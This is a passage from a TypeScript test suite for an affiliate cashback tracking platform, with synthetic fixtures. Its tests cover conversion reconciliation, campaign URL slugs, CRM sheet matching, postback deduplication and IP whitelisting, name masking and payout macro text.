  assert.equal(tracked.conversionDetails?.txnId, 'TXN-LIVE-1');
  assert.equal(tracked.conversionDetails?.gaid, 'gaid-uuid-1');

  // Rejecting conversion immediately zeroes campaign & dashboard KPIs
  await applyBackendStoreAction(
    'update_conversion_status',
    { id: store.conversions[0].id, status: 'rejected' },
    store
  );
  assert.equal(store.campaigns[0].conversions, 0);
  assert.equal(store.campaigns[0].revenue, 0);
  const kpisAfterReject = calculateDashboardKPIs(store.campaigns, undefined, {
    submissions: store.submissions,
    conversions: store.conversions,
  });
  assert.equal(kpisAfterReject.totalConversions, 0);
  assert.equal(kpisAfterReject.totalRevenue, 0);
  assert.equal(kpisAfterReject.totalSubmissions, 1);

  // Deleting conversion keeps everything reconciled cleanly
  await applyBackendStoreAction(
    'delete_conversion',
    { id: store.conversions[0].id },
    store
  );
  assert.equal(store.conversions.length, 0);
  const reconciled = reconcileCampaignMetricsFromLedger(
    store.campaigns,
    store.submissions,
    store.conversions
  );
  assert.equal(reconciled[0].conversions, 0);
  assert.equal(reconciled[0].revenue, 0);
});

test('Campaign-name clean URLs (/{CampaignName}/Campaign) handle PascalCase slugs, collision disambiguation, case-insensitive resolution, and public route detection', async () => {
  const {
    buildCampaignUrlSlug,
    resolveCampaignBySlug,
    isPublicCrosXRoutePath,
    buildCampaignPermanentLinks,
  } = await import('./crosx-logic.ts');

  const angelOne: CampaignRecord = {
    ...sampleCampaigns[0],
    id: 'CMP-701',
    name: 'Angel One',
    status: 'active',
  };
  const upstoxPrimary: CampaignRecord = {
    ...sampleCampaigns[0],
    id: 'CMP-702',
    name: 'Upstox',
    status: 'active',
  };
  const upstoxDuplicate: CampaignRecord = {
    ...sampleCampaigns[0],
    id: 'CMP-703',
    name: 'Upstox',
    status: 'paused',
  };
  const all = [angelOne, upstoxPrimary, upstoxDuplicate];

  assert.equal(buildCampaignUrlSlug(angelOne, all), 'AngelOne');
  assert.equal(buildCampaignUrlSlug(upstoxPrimary, all), 'Upstox');
  assert.equal(buildCampaignUrlSlug(upstoxDuplicate, all), 'Upstox2');

  const angelLinks = buildCampaignPermanentLinks(angelOne, {
    origin: 'https://crosmo.crosx.in',
    allCampaigns: all,
    templateExists: true,
  });
  assert.equal(angelLinks.userSubmissionUrl.url, 'https://crosmo.crosx.in/AngelOne/Campaign');
  assert.equal(angelLinks.userSubmissionUrl.appRoute, '/AngelOne/Campaign');

  // Case-insensitive & separator-tolerant slug resolution
  assert.equal(resolveCampaignBySlug('AngelOne', all)?.id, 'CMP-701');
  assert.equal(resolveCampaignBySlug('angelone', all)?.id, 'CMP-701');
  assert.equal(resolveCampaignBySlug('angel-one', all)?.id, 'CMP-701');
  assert.equal(resolveCampaignBySlug('upstox', all)?.id, 'CMP-702');
  assert.equal(resolveCampaignBySlug('Upstox2', all)?.id, 'CMP-703');

  // Public route detection
  assert.equal(isPublicCrosXRoutePath('/AngelOne/Campaign'), true);
  assert.equal(isPublicCrosXRoutePath('/upstox/campaign'), true);
  assert.equal(isPublicCrosXRoutePath('/Upstox/Campaign/'), true);
  assert.equal(isPublicCrosXRoutePath('/AngelOne/Invalid'), false);
  assert.equal(isPublicCrosXRoutePath('/'), true);
  assert.equal(isPublicCrosXRoutePath('/admin'), false);
  assert.equal(isPublicCrosXRoutePath('/track/campaign'), true);
  assert.equal(isPublicCrosXRoutePath('/l/abc12345'), true);
  assert.equal(isPublicCrosXRoutePath('/r/abc12345'), true);
});

test('CRM Management parser & Reports auto-matcher fetches unmasked User & Referral details and blocks 1:1 duplicates', async () => {
  const {
    parseCrmDelimitedText,
    normalizeCrmUploadedRows,
    matchCrmRowsAgainstReports,
    hashUpiId,
  } = await import('./crosx-logic.ts');

  const csvSheet = [
    'UPI ID,Mobile,Email,Campaign,Event,Status,Payout,Transaction ID',
    'shyam@okaxis,,shyam@example.com,Angel One,Account Opened,APPROVED,500,CRM-101',
    ',+91 98765-43211,neha@example.com,Angel One,Account Opened,confirmed,500,CRM-102',
    'shyam@okaxis,9876543210,shyam@example.com,Angel One,Account Opened,1,500,CRM-103',
    'ghost@okicici,9000000000,ghost@example.com,Angel One,Account Opened,approved,500,CRM-104',
  ].join('\n');

  const parsed = parseCrmDelimitedText(csvSheet);
  assert.equal(parsed.headers.length, 8);
  assert.equal(parsed.rows.length, 4);

  const normalized = normalizeCrmUploadedRows(parsed.headers, parsed.rows);
  assert.equal(normalized.length, 4);
  assert.equal(normalized[0].status, 'approved');
  assert.equal(normalized[1].status, 'approved');
  assert.equal(normalized[2].status, 'approved');

  const campAngel: CampaignRecord = {
    ...sampleCampaigns[0],
    id: 'CMP-CRM-1',
    offerId: 'OFR-CRM-1',
    name: 'Angel One',
    brand: 'Angel One',
    currency: 'INR',
    exchangeRateToInr: 1,
    advertiserPayout: 500,
    payoutAmount: 200,
    referralPayout: 100,
    status: 'active',
  };

  const mockSubmissions: {
    id: string;
    campaignId: string;
    campaignName: string;
    offerId?: string;
    clickId: string;
    subId?: string;
    leadEmail: string;
    ipAddress: string;
    status: string;
    referralId?: string | null;
    timestamp: string;
    userData: Record<string, string | number | boolean>;
  }[] = [
    {
      id: 'SUB-CRM-1',
      campaignId: 'CMP-CRM-1',
      campaignName: 'Angel One',
      offerId: 'OFR-CRM-1',
      clickId: 'shyam@okaxis',
      subId: 'REF-RAM-01',
      leadEmail: 'shyam@example.com',
      ipAddress: '103.42.19.10',
      status: 'pending',
      referralId: 'REF-RAM-01',
      timestamp: '2026-12-10T10:00:00.000Z',
      userData: {
        upi_id: 'shyam@okaxis',
        full_name: 'Shyam Verma',
        mobile: '9876543210',
        email: 'shyam@example.com',
        referrer_name: 'Ram Kumar',
        referrer_upi: 'ram@ybl',
      },
    },
    {
      id: 'SUB-CRM-2',
      campaignId: 'CMP-CRM-1',
      campaignName: 'Angel One',
      offerId: 'OFR-CRM-1',
      clickId: 'neha@oksbi',
      subId: 'direct',
      leadEmail: 'neha@example.com',
      ipAddress: '103.42.19.11',
      status: 'pending',
      referralId: null,
      timestamp: '2026-12-10T11:00:00.000Z',
      userData: {
        upi_id: 'neha@oksbi',
        full_name: 'Neha Singh',
        mobile: '9876543211',
        email: 'neha@example.com',
      },
    },
  ];

  const mockReferrals = [
    {
      id: 'REF-REC-1',
      campaignId: 'CMP-CRM-1',
      offerId: 'OFR-CRM-1',
      campaignName: 'Angel One',
      referrerId: 'REF-RAM-01',
      referrerName: 'Ram Kumar',
      referrerEmail: 'ram@example.com',
      referredUserName: 'Shyam Verma',
      referredUserEmail: 'shyam@example.com',
      referredUpiHash: hashUpiId('shyam@okaxis'),
      sameUpiFlagged: false,
      linkedEventIdentifier: 'account_opened',
      attributionModel: 'first_referrer' as const,
      conversionCompleted: false,
      payoutAmount: 100,
      currency: 'INR' as const,
      exchangeRateToInr: 1,
      status: 'pending' as const,
      notes: '',
      createdAt: '2026-12-10T09:50:00.000Z',
    },
  ];

  const summary = matchCrmRowsAgainstReports(normalized, {
    campaigns: [campAngel],
    submissions: mockSubmissions,
    conversions: [],
    referrals: mockReferrals,
  });

  assert.equal(summary.readyToConvertCount, 2);
  assert.equal(summary.referralLinkedCount, 1);
  assert.equal(summary.alreadyConvertedCount, 1); // 3rd row is duplicate of Shyam within same sheet
  assert.equal(summary.unmatchedCount, 1);

  const rowShyam = summary.rows[0];
  assert.equal(rowShyam.matchStatus, 'ready_to_convert');
  assert.equal(rowShyam.userUpiId, 'shyam@okaxis');
  assert.equal(rowShyam.userFullName, 'Shyam Verma');
  assert.equal(rowShyam.referrerName, 'Ram Kumar');
  assert.equal(rowShyam.referrerUpi, 'ram@ybl');
  assert.equal(rowShyam.referralRecordId, 'REF-REC-1');

  const rowNeha = summary.rows[1];
  assert.equal(rowNeha.matchStatus, 'ready_to_convert');
  assert.equal(rowNeha.matchMethod, 'mobile');
  assert.equal(rowNeha.userUpiId, 'neha@oksbi');
  assert.equal(rowNeha.userFullName, 'Neha Singh');
});

test('Backend import_crm_conversions triggers conversions, unlocks referrals, and updates campaign KPIs', async () => {
  const { hashUpiId } = await import('./crosx-logic.ts');
  const { applyBackendStoreAction } = await import('./backend-tracking-engine.ts');

  const camp: CampaignRecord = {
    ...sampleCampaigns[0],
    id: 'CMP-CRM-BE',
    offerId: 'OFR-CRM-BE',
    name: 'Upstox Demat',
    brand: 'Upstox',
    currency: 'INR',
    exchangeRateToInr: 1,
    advertiserPayout: 400,
    payoutAmount: 150,
    referralPayout: 75,
    status: 'active',
    clicks: 1,
    conversions: 0,
    revenue: 0,
    payoutTotal: 0,
  };

  const mockStore: any = {
    campaigns: [camp],
    submissions: [
      {
        id: 'SUB-BE-1',
        campaignId: 'CMP-CRM-BE',
        campaignName: 'Upstox Demat',
        offerId: 'OFR-CRM-BE',
        clickId: 'shyam@okaxis',
        subId: 'RAM123',
        leadEmail: 'shyam@example.com',
        ipAddress: '103.42.19.10',
        status: 'pending',
        referralId: 'RAM123',
        timestamp: '2026-12-10T10:00:00.000Z',
        userData: {
          upi_id: 'shyam@okaxis',
          full_name: 'Shyam Verma',
        },
      },
    ],
    clicks: [],
    conversions: [],
    referrals: [
      {
        id: 'REF-BE-1',
        campaignId: 'CMP-CRM-BE',
        offerId: 'OFR-CRM-BE',
        campaignName: 'Upstox Demat',
        referrerId: 'RAM123',
        referrerName: 'Ram Kumar',
        referrerEmail: 'ram@example.com',
        referrerUpi: 'ram@ybl',
        referredUserName: 'Shyam Verma',
        referredEmail: 'shyam@example.com',
        referredUpi: 'shyam@okaxis',
        referredUpiHash: hashUpiId('shyam@okaxis'),
        referralCode: 'RAM123',
        rewardAmount: 75,
        currency: 'INR',
        exchangeRateToInr: 1,
        status: 'pending',
        conversionCompleted: false,
        sameUpiFlagged: false,
        createdAt: '2026-12-10T09:55:00.000Z',
      },
    ],
    trackers: [],
    trackerOpenEvents: [],
    postbackConfig: {
      enabled: true,
      url: 'https://crosmo.crosx.in/api/tracking/engine',
      canonicalIngestUrl: 'https://crosmo.crosx.in/api/tracking/engine',
      ipWhitelistEnforced: false,
      parameters: [],
    },
    ipWhitelist: [],
    templates: [],
    apiKeys: [],
    payments: [],
    billings: [],
    activityLogs: [],
    trackingTelemetryLogs: [],
    settings: {
      exchangeRates: { INR: 1, USD: 84, EUR: 90, GBP: 105 },
      strictFraudFiltering: false,
    },
    engineBootTimestamp: new Date().toISOString(),
    totalProcessedEvents: 0,
  };

  const res = await applyBackendStoreAction(
    'import_crm_conversions',
    {
      fileName: 'upstox-december.xlsx',
      items: [
        {
          submissionId: 'SUB-BE-1',
          campaignId: 'CMP-CRM-BE',
          clickId: 'shyam@okaxis',
          userUpiId: 'shyam@okaxis',
          subId: 'RAM123',
          referralRecordId: 'REF-BE-1',
          event: 'account_opened',
          status: 'approved',
          revenueInr: 400,
          txnId: 'CRM-UPSTOX-01',
        },
      ],
    },
    mockStore
  );

  assert.equal(res.ok, true);
  assert.equal(mockStore.conversions.length, 1);
  assert.equal(mockStore.conversions[0].trackingMethod, 'CRM');
  assert.equal(mockStore.conversions[0].submissionId, 'SUB-BE-1');
  assert.equal(mockStore.submissions[0].status, 'verified');
  assert.equal(mockStore.referrals[0].status, 'approved');
  assert.equal(mockStore.referrals[0].conversionCompleted, true);
  assert.equal(mockStore.campaigns[0].conversions, 1);
  assert.equal(mockStore.campaigns[0].revenue, 400);
});

test('Postback engine hardening: cross-campaign same UPI, flexible event names, strict referral isolation, auto IP whitelist, and collision-proof IDs', async () => {
  const {
    normalizePostbackStatusAlias,
    isAuthorizedCampaignEventMatch,
    hashUpiId,
  } = await import('./crosx-logic.ts');
  const { processTrackingPostbackIngestion } = await import(
    './backend-tracking-engine.ts'
  );

  // 1. Status aliases & flexible event names
  assert.equal(normalizePostbackStatusAlias('APPROVED'), 'approved');
  assert.equal(normalizePostbackStatusAlias('confirmed'), 'approved');
  assert.equal(normalizePostbackStatusAlias(1), 'approved');
  assert.equal(normalizePostbackStatusAlias('declined'), 'rejected');
  assert.equal(normalizePostbackStatusAlias('0'), 'rejected');
  assert.equal(normalizePostbackStatusAlias('hold'), 'pending');

  const customEvts = [{ identifier: 'evt_demat_01', name: 'Account Opened' }];
  assert.equal(isAuthorizedCampaignEventMatch('Account Opened', customEvts), true);
  assert.equal(isAuthorizedCampaignEventMatch('account_opened', customEvts), true);
  assert.equal(isAuthorizedCampaignEventMatch('Lead', customEvts), true);
  assert.equal(isAuthorizedCampaignEventMatch('sale', customEvts), true);
  assert.equal(isAuthorizedCampaignEventMatch('evt_demat_01', customEvts), true);
  assert.equal(isAuthorizedCampaignEventMatch('malicious_xyz_fake', customEvts), false);

  const campA: CampaignRecord = {
    ...sampleCampaigns[0],
    id: 'CMP-PB-A',
    offerId: 'OFR-PB-A',
    name: 'Paytm Money',
    trackingUrl: 'https://adv.example.com/click?offer_id=EXT111&c={c}&x={x}',
    currency: 'INR',
    exchangeRateToInr: 1,
    advertiserPayout: 300,
    payoutAmount: 120,
    referralPayout: 50,
    conversionEvents: [
      {
        id: 'e1',
        name: 'Account Opened',
        identifier: 'evt_paytm_open',
        description: 'Open',
        active: true,
        payoutMappingInr: 120,
      },
    ],
    payableEventId: 'evt_paytm_open',
    status: 'active',
    conversions: 0,
    revenue: 0,
    payoutTotal: 0,
  };

  const campB: CampaignRecord = {
    ...campA,
    id: 'CMP-PB-B',
    offerId: 'OFR-PB-B',
    name: 'Angel One',
    trackingUrl: 'https://adv.example.com/click?offer_id=EXT222&c={c}&x={x}',
    conversionEvents: [
      {
        id: 'e2',
        name: 'Account Opened',
        identifier: 'evt_angel_open',
        description: 'Open',
        active: true,
        payoutMappingInr: 120,
      },
    ],
    payableEventId: 'evt_angel_open',
  };

  const store: any = {
    campaigns: [campA, campB],
    submissions: [
      {
        id: 'SUB-A',
        campaignId: 'CMP-PB-A',
        campaignName: 'Paytm Money',
        offerId: 'OFR-PB-A',
        clickId: 'sameuser@okaxis',
        subId: 'direct',
        leadEmail: 'same@example.com',
        ipAddress: '103.10.10.1',
        status: 'pending',
        timestamp: '2026-12-10T10:00:00.000Z',
        userData: { upi_id: 'sameuser@okaxis' },
      },
      {
        id: 'SUB-B',
        campaignId: 'CMP-PB-B',
        campaignName: 'Angel One',
        offerId: 'OFR-PB-B',
        clickId: 'sameuser@okaxis',
        subId: 'direct',
        leadEmail: 'same@example.com',
        ipAddress: '103.10.10.1',
        status: 'pending',
        timestamp: '2026-12-10T11:00:00.000Z',
        userData: { upi_id: 'sameuser@okaxis' },
      },
    ],
    clicks: [],
    conversions: [],
    referrals: [
      {
        id: 'REF-UNRELATED',
        campaignId: 'CMP-PB-A',
        offerId: 'OFR-PB-A',
        campaignName: 'Paytm Money',
        referrerId: 'OTHER-REF',
        referrerName: 'Someone Else',
        referrerEmail: 'other@example.com',
        referrerUpi: 'other@ybl',
        referredUserName: 'Different Person',
        referredEmail: 'diff@example.com',
        referredUpi: 'different@okaxis',
        referredUpiHash: hashUpiId('different@okaxis'),
        referralCode: 'OTHER-REF',
        rewardAmount: 50,
        currency: 'INR',
        exchangeRateToInr: 1,
        status: 'pending',
        conversionCompleted: false,
        sameUpiFlagged: false,
        createdAt: '2026-12-10T09:00:00.000Z',
      },
    ],
    trackers: [],
    trackerOpenEvents: [],
    postbackConfig: {
      enabled: true,
      url: 'https://crosmo.crosx.in/api/tracking/engine',
      canonicalIngestUrl: 'https://crosmo.crosx.in/api/tracking/engine',
      ipWhitelistEnforced: false,
      parameters: [],
    },
    ipWhitelist: [
      {
        id: 'IP-1',
        ipAddress: '203.0.113.10/32',
        label: 'Advertiser Server',
        status: 'active',
        addedDate: '2026-12-01',
      },
    ],
    templates: [],
    apiKeys: [],
    payments: [],
    billings: [],
    activityLogs: [],
    trackingTelemetryLogs: [],
    settings: {
      exchangeRates: { INR: 1, USD: 84, EUR: 90, GBP: 105 },
      strictFraudFiltering: false,
    },
    engineBootTimestamp: new Date().toISOString(),
    totalProcessedEvents: 0,
  };

  // 2. Postback for Campaign A using external offer_id EXT111 + space-separated event "Account Opened"
  const pbA = await processTrackingPostbackIngestion(
    {
      protocol: 'GET',
      mode: 'production',
      clickId: 'sameuser@okaxis',
      offerId: 'EXT111',
      event: 'Account Opened',
      status: 'approved',
      ip: '203.0.113.10',
    },
    store
  );
  assert.equal(pbA.ok, true);
  assert.equal(pbA.statusCode, 200);
  assert.equal(pbA.conversion?.campaignId, 'CMP-PB-A');
  assert.equal(pbA.matchedSubmissionId, 'SUB-A');
  // Unrelated pending referral must NOT be falsely approved!
  assert.equal(pbA.unlockedReferralId, null);
  assert.equal(store.referrals[0].status, 'pending');

  // 3. Same UPI completes Campaign B ("Account Opened") -> must NOT be 409 blocked!
  const pbB = await processTrackingPostbackIngestion(
    {
      protocol: 'GET',
      mode: 'production',
      clickId: 'sameuser@okaxis',
      offerId: 'EXT222',
      event: 'Account Opened',
      status: 'approved',
      ip: '203.0.113.10',
    },
    store
  );
  assert.equal(pbB.ok, true);
  assert.equal(pbB.statusCode, 200);
  assert.equal(pbB.conversion?.campaignId, 'CMP-PB-B');
  assert.equal(pbB.matchedSubmissionId, 'SUB-B');

  // 4. Duplicate postback for Campaign A must still be blocked 409
  const pbADup = await processTrackingPostbackIngestion(
    {
      protocol: 'GET',
      mode: 'production',
      clickId: 'sameuser@okaxis',
      offerId: 'EXT111',
      event: 'Account Opened',
      status: 'approved',
      ip: '203.0.113.10',
    },
    store
  );
  assert.equal(pbADup.ok, false);
  assert.equal(pbADup.statusCode, 409);

  // 5. Auto IP Whitelist enforcement when postbackConfig.ipWhitelistEnforced is true
  store.postbackConfig.ipWhitelistEnforced = true;
  const pbBlockedIp = await processTrackingPostbackIngestion(
    {
      protocol: 'GET',
      mode: 'production',
      clickId: 'another@okaxis',
      campaignId: 'CMP-PB-A',
      event: 'lead',
      ip: '198.51.100.77',
    },
    store
  );
  assert.equal(pbBlockedIp.ok, false);
  assert.equal(pbBlockedIp.statusCode, 403);
  assert.equal(pbBlockedIp.ipCheck.enforced, true);
  assert.equal(pbBlockedIp.ipCheck.allowed, false);

  // 6. Collision-proof conversion IDs even after deleting an earlier conversion
  store.postbackConfig.ipWhitelistEnforced = false;
  const firstId = store.conversions[0].id;
  store.conversions = store.conversions.filter((c: any) => c.id !== firstId);
  const pbC = await processTrackingPostbackIngestion(
    {
      protocol: 'GET',
      mode: 'production',
      clickId: 'freshuser@okaxis',
      campaignId: 'CMP-PB-A',
      event: 'lead',
      ip: '203.0.113.10',
    },
    store
  );
  assert.equal(pbC.ok, true);
  assert.notEqual(pbC.conversion?.id, firstId);
  assert.notEqual(pbC.conversion?.id, store.conversions[1]?.id);
});

test('DSA performance & correctness: hash-indexed 1:1 mapping and 500-row CRM matching over 1,000 submissions', () => {
  const camp: CampaignRecord = {
    id: 'CMP-DSA-1',
    offerId: 'OFR-DSA-1',
    name: 'AngelOne Scale',
    brand: 'AngelOne',
    category: 'Fintech',
    status: 'active',
    payoutModel: 'CPA',
    payoutAmount: 250,
    advertiserPayout: 500,
    referralPayout: 100,
    sourceCurrency: 'INR',
    exchangeRateToInr: 1,
    trackingUrl: 'https://example.com/offer?c={c}',
    payableEventId: 'kyc_approved',
    conversionEvents: [{ id: 'ev1', name: 'KYC Approved', identifier: 'kyc_approved', payout: 250 }],
    clicks: 1000,
    conversions: 0,
    revenue: 0,
    payoutTotal: 0,
    createdAt: '2026-12-01T00:00:00.000Z',
  } as unknown as CampaignRecord;

  const subs = Array.from({ length: 1000 }, (_, i) => ({
    id: `SUB-${1000 + i}`,
    campaignId: 'CMP-DSA-1',
    campaignName: 'AngelOne Scale',
    offerId: 'OFR-DSA-1',
    clickId: `user${i}@okaxis`,
    subId: 'direct',
    leadEmail: `user${i}@example.com`,
    ipAddress: '103.21.1.1',
    status: 'pending',
    referralId: null,
    timestamp: new Date(Date.UTC(2026, 11, 1, 0, i)).toISOString(),
    userData: {
      upi_id: `user${i}@okaxis`,
      full_name: `User Name ${i}`,
      mobile: `98765${String(i).padStart(5, '0')}`,
      email: `user${i}@example.com`,
    },
  }));

  const convs = Array.from({ length: 200 }, (_, i) => ({
    id: `CNV-${i}`,
    conversionId: `TXN-${i}`,
    clickId: `user${i}@okaxis`,
    campaignId: 'CMP-DSA-1',
    submissionId: i < 100 ? `SUB-${1000 + i}` : undefined,
    status: 'approved',
    eventType: 'kyc_approved',
  }));

  const t0 = performance.now();
  const oneToOne = mapConversionsToSubmissionsOneToOne(subs, convs);
  const crmRows = normalizeCrmUploadedRows(
    ['UPI ID', 'Campaign', 'Event', 'Status'],
    Array.from({ length: 500 }, (_, i) => [
      `user${i}@okaxis`,
      'AngelOne Scale',
      'kyc_approved',
      'approved',
    ])
  );
  const summary = matchCrmRowsAgainstReports(crmRows, {
    campaigns: [camp],
    submissions: subs,
    conversions: convs,
    referrals: [],
    defaultCampaignId: 'CMP-DSA-1',
    defaultEvent: 'kyc_approved',
  });
  const elapsedMs = performance.now() - t0;

  assert.equal(oneToOne.size, 200);
  assert.equal(summary.alreadyConvertedCount, 200);
  assert.equal(summary.readyToConvertCount, 300);
  assert.equal(summary.unmatchedCount, 0);
  assert.ok(elapsedMs < 500, `Expected linear hash-indexed matching under 500ms, took ${elapsedMs.toFixed(1)}ms`);
});

test('formatMaskedPersonName masks referrer names strictly for public submission page privacy', async () => {
  const { formatMaskedPersonName } = await import('./crosx-logic.ts');

  assert.equal(formatMaskedPersonName('Rahul Sharma'), 'Ra*** Sh****');
  assert.equal(formatMaskedPersonName('Santanu'), 'Sa*****');
  assert.equal(formatMaskedPersonName('A B'), 'A* B*');
  assert.equal(formatMaskedPersonName('Al Jo'), 'A* J*');
  assert.equal(formatMaskedPersonName('rahul.partner@okaxis'), 'ra*** pa*****');
  assert.equal(formatMaskedPersonName('   '), 'Verified Partner');
  assert.equal(formatMaskedPersonName(null), 'Verified Partner');
  assert.equal(formatMaskedPersonName(undefined), 'Verified Partner');
});

test('Global Postback config uses click_id={click_id}&sub_id={sub1} (no sig) and redirect fallback defaults to click_id & sub1', async () => {
  const { INITIAL_POSTBACK_CONFIG } = await import('./mock-data.ts');
  const { buildAdvertiserRedirectUrl } = await import('./crosx-logic.ts');

  assert.equal(INITIAL_POSTBACK_CONFIG.url.includes('sig='), false);
  assert.equal(INITIAL_POSTBACK_CONFIG.url.includes('payout='), false);
  assert.equal(INITIAL_POSTBACK_CONFIG.url.includes('click_id={click_id}'), true);
  assert.equal(INITIAL_POSTBACK_CONFIG.url.includes('sub_id={sub1}'), true);
  assert.equal(
    INITIAL_POSTBACK_CONFIG.parameters.some((p) => p.key.toLowerCase() === 'sig'),
    false
  );
  assert.equal(
    INITIAL_POSTBACK_CONFIG.parameters.some((p) => p.key.toLowerCase() === 'payout'),
    false
  );
  assert.equal(INITIAL_POSTBACK_CONFIG.parameters.length, 10);
  assert.equal(
    INITIAL_POSTBACK_CONFIG.parameters.find((p) => p.key === 'click_id')?.macro,
    '{click_id}'
  );
  assert.equal(
    INITIAL_POSTBACK_CONFIG.parameters.find((p) => p.key === 'sub_id')?.macro,
    '{sub1}'
  );

  const directCx = buildAdvertiserRedirectUrl(
    { id: 'CMP-1', offerId: 'OFR-1', trackingUrl: 'https://client.tld/go?oid=99&c={c}&x={x}', trackingMethod: 'S2S' },
    'rahul@okaxis',
    'REF77'
  );
  assert.equal(directCx, 'https://client.tld/go?oid=99&c=rahul%40okaxis&x=REF77');

  const customParamWithCxMacros = buildAdvertiserRedirectUrl(
    { id: 'CMP-1', offerId: 'OFR-1', trackingUrl: 'https://client.tld/go?aff_click_id={c}&p1={x}', trackingMethod: 'S2S' },
    'rahul@okaxis',
    'REF77'
  );
  assert.equal(customParamWithCxMacros, 'https://client.tld/go?aff_click_id=rahul%40okaxis&p1=REF77');

  const emptyCxKeys = buildAdvertiserRedirectUrl(
    { id: 'CMP-1', offerId: 'OFR-1', trackingUrl: 'https://client.tld/go?oid=99&c=&x=', trackingMethod: 'S2S' },
    'rahul@okaxis',
    'REF77'
  );
  assert.equal(emptyCxKeys, 'https://client.tld/go?oid=99&c=rahul%40okaxis&x=REF77');

  // Default fallback when advertiser link has no macros: pass c -> click_id and x -> sub1
  const autoAppendClientParams = buildAdvertiserRedirectUrl(
    { id: 'CMP-1', offerId: 'OFR-1', trackingUrl: 'https://client.tld/go?oid=99', trackingMethod: 'S2S' },
    'rahul@okaxis',
    'REF77'
  );
  assert.equal(autoAppendClientParams, 'https://client.tld/go?oid=99&click_id=rahul%40okaxis&sub1=REF77');
});

test('Non-payable funnel events (e.g. complete_install) do NOT credit Revenue, Payout, or EPC when payableEventId is a later milestone', async () => {
  const {
    isPayableCampaignEvent,
    reconcileCampaignMetricsFromLedger,
    calculateDashboardKPIs,
  } = await import('./crosx-logic.ts');
  const {
    createEmptyBackendStore,
    processTrackingSubmissionIntake,
    processTrackingPostbackIngestion,
  } = await import('./backend-tracking-engine.ts');

  const store = createEmptyBackendStore();
  const payzappCampaign: CampaignRecord = {
    ...sampleCampaigns[0],
    id: 'OFR-1',
    offerId: 'OFR-1',
    name: 'PayZapp',
    brand: 'HDFC PayZapp',
    currency: 'INR',
    exchangeRateToInr: 1,
    advertiserPayout: 40,
    payoutAmount: 20,
    referralPayout: 20,
    payableEventId: '5_times_rs_100_upi',
    conversionEvents: [
      { id: 'evt-1', name: 'App Install', identifier: 'complete_install', description: 'App install milestone', active: true },
      { id: 'evt-2', name: '5 Times + 150 + Transaction', identifier: '5_times_rs_100_upi', description: '5 transactions payable goal', active: true },
    ],
    status: 'active',
    clicks: 0,
    conversions: 0,
    revenue: 0,
    payoutTotal: 0,
  };
  store.campaigns.push(payzappCampaign);

  assert.equal(isPayableCampaignEvent('complete_install', payzappCampaign), false);
  assert.equal(isPayableCampaignEvent('install', payzappCampaign), false);
  assert.equal(isPayableCampaignEvent('5_times_rs_100_upi', payzappCampaign), true);
  assert.equal(isPayableCampaignEvent('5 Times + 150 + Transaction', payzappCampaign), true);

  await processTrackingSubmissionIntake(
    {
      campaignId: 'OFR-1',
      clickId: 'amal@ptaxis',
      subId: 'direct',
      leadEmail: 'amal@example.com',
      userData: { upi_id: 'amal@ptaxis', full_name: 'Amal' },
      ipAddress: '103.50.10.20',
      userAgent: 'Mozilla/5.0 (Linux; Android 14)',
    },
    store
  );

  // Only install event fires with advertiser payout=15.50
  const installPb = await processTrackingPostbackIngestion(
    {
      clickId: 'amal@ptaxis',
      subId: 'direct',
      offerId: 'OFR-1',
      event: 'complete_install',
      payout: '15.50',
      txId: 'TXN-INST-1',
      ip: '192.168.1.50',
    },
    store
  );
  assert.equal(installPb.ok, true);
  assert.equal(store.conversions.length, 1);
  assert.equal(store.conversions[0].isPayableEvent, false);
  assert.equal(store.conversions[0].payout, 0);
  assert.equal(store.conversions[0].revenue, 0);
  assert.equal(store.conversions[0].status, 'pending');
  assert.equal(store.submissions[0].status, 'pending');

  const kpisAfterInstall = calculateDashboardKPIs(store.campaigns, undefined, {
    submissions: store.submissions,
    conversions: store.conversions,
  });
  assert.equal(kpisAfterInstall.totalRevenue, 0);
  assert.equal(kpisAfterInstall.totalConversions, 1);
  assert.equal(kpisAfterInstall.epc, 0);

  // Now the actual payable event arrives
  const payablePb = await processTrackingPostbackIngestion(
    {
      clickId: 'amal@ptaxis',
      subId: 'direct',
      offerId: 'OFR-1',
      event: '5_times_rs_100_upi',
      payout: '40',
      txId: 'TXN-PAY-1',
      ip: '192.168.1.50',
    },
    store
  );
  assert.equal(payablePb.ok, true);
  assert.equal(store.conversions.length, 2);
  const payableConv = store.conversions.find((c) => c.txnId === 'TXN-PAY-1');
  assert.ok(payableConv);
  assert.equal(payableConv?.isPayableEvent, true);
  assert.equal(payableConv?.status, 'approved');
  assert.equal(payableConv?.payout, 20);
  assert.equal(payableConv?.revenue, 40);
  assert.equal(store.submissions[0].status, 'verified');

  const reconciled = reconcileCampaignMetricsFromLedger(
    store.campaigns,
    store.submissions,
    store.conversions
  );
  assert.equal(reconciled[0].conversions, 2);
  assert.equal(reconciled[0].revenue, 40);
  assert.equal(reconciled[0].payoutTotal, 20);

  const kpisAfterPayable = calculateDashboardKPIs(reconciled, undefined, {
    submissions: store.submissions,
    conversions: store.conversions,
  });
  assert.equal(kpisAfterPayable.totalRevenue, 40);
  assert.equal(kpisAfterPayable.totalConversions, 2);
  assert.equal(kpisAfterPayable.epc, 40);
});

test('Dynamic {PAYOUT} macro in campaign steps interpolates each user exact cashback including custom partner referral splits', async () => {
  const {
    interpolateCampaignStepPayout,
    resolveCampaignProcessAndWarning,
  } = await import('./crosx-logic.ts');

  assert.equal(
    interpolateCampaignStepPayout(
      'After Completing All The Process You Will Get Flat {PAYOUT} Cashback..!',
      100
    ),
    'After Completing All The Process You Will Get Flat ₹100 Cashback..!'
  );
  // Avoid double ₹₹ when admin writes ₹{PAYOUT}
  assert.equal(
    interpolateCampaignStepPayout('Earn ₹{Payout} instant cashback', 150),
    'Earn ₹150 instant cashback'
  );

  const campaign = {
    name: 'PayZapp Offer',
    brand: 'PayZapp',
    payoutAmount: 50,
    currency: 'INR' as const,
    exchangeRateToInr: 1,
    payableEventId: 'kyc_approved',
    conversionEvents: [],
    processSteps: [
      'Enter your UPI ID and install the app.',
      'After Completing All The Process You Will Get Flat {PAYOUT} Cashback..!',
    ],
    warningNotice: 'Complete KYC to unlock your {Payout} reward.',
  };

  // Default user (Ram's campaign default = ₹50)
  const defaultResolved = resolveCampaignProcessAndWarning(campaign);
  assert.equal(
    defaultResolved.steps[1],
    'After Completing All The Process You Will Get Flat ₹50 Cashback..!'
  );
  assert.equal(
    defaultResolved.warningNotice,
    'Complete KYC to unlock your ₹50 reward.'
  );

  // Ram sets custom payout 100 for Shaam
  const shaamResolved = resolveCampaignProcessAndWarning(campaign, {
    userPayoutInr: 100,
  });
